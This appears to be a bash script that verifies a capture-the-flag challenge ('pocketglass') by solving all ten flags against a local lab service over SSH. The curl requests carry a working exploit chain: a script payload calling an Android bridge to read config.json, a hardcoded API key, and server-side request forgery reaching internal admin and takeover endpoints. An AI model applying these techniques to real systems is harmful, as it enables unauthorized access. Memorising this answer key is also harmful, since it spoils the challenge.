#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."
KEY="keys/ctfbuilder_ed25519"; PORT=2212; HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=60)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
check() {
    local n="$1" got="$2" want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'pocketglass-god-rootchain:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then echo "flag $n: OK ($got)"; else echo "flag $n: MISMATCH got='$got' want='$want'" >&2; exit 1; fi
}
jget() { python3 -c "import sys,json;print(json.load(sys.stdin)['$1'])"; }

echo "== Service status =="; SSH "systemctl is-active pocketglass.service"

R=$(SSH "curl -s http://127.0.0.1:5000/api/ping"); check 1 "$(echo "$R" | jget flag_1)"
R=$(SSH "curl -s -G http://127.0.0.1:5000/qa/linkpreview --data-urlencode 'html=<script>Android.readLocalFile(\"config.json\")</script>'")
check 2 "$(echo "$R" | jget flag_2)"; check 3 "$(echo "$R" | jget flag_3)"
R=$(SSH "curl -s -H 'X-Api-Key: rpt_svc_4e8c1a9f03b7' http://127.0.0.1:5000/svc/reporting/ping"); check 4 "$(echo "$R" | jget flag_4)"
R=$(SSH "curl -s -H 'X-Api-Key: rpt_svc_4e8c1a9f03b7' -G http://127.0.0.1:5000/svc/reporting/chart --data-urlencode 'url=http://example.com'"); check 5 "$(echo "$R" | jget flag_5)"
R=$(SSH "curl -s -H 'X-Api-Key: rpt_svc_4e8c1a9f03b7' -G http://127.0.0.1:5000/svc/reporting/chart --data-urlencode 'url=http://127.0.0.1:5000/internal/health'"); check 6 "$(echo "$R" | jget flag_6)"
R=$(SSH "curl -s http://127.0.0.1:5000/api/segmentation-check"); check 7 "$(echo "$R" | jget flag_7)"
R=$(SSH "curl -s -H 'X-Api-Key: rpt_svc_4e8c1a9f03b7' -G http://127.0.0.1:5000/svc/reporting/chart --data-urlencode 'url=http://127.0.0.1:5000/internal/admin/ping'"); check 8 "$(echo "$R" | jget flag_8)"
R=$(SSH "curl -s -H 'X-Api-Key: rpt_svc_4e8c1a9f03b7' -G http://127.0.0.1:5000/svc/reporting/chart --data-urlencode 'url=http://127.0.0.1:5000/internal/admin/users'"); check 9 "$(echo "$R" | jget flag_9)"
R=$(SSH "curl -s -H 'X-Api-Key: rpt_svc_4e8c1a9f03b7' -G http://127.0.0.1:5000/svc/reporting/chart --data-urlencode 'url=http://127.0.0.1:5000/internal/admin/takeover'")
FETCHED=$(echo "$R" | jget fetched)
ROOTFLAG=$(echo "$FETCHED" | python3 -c "import sys,json;print(json.load(sys.stdin)['root_flag'])")
check 10 "$ROOTFLAG"

echo; echo "All 10 flags verified."
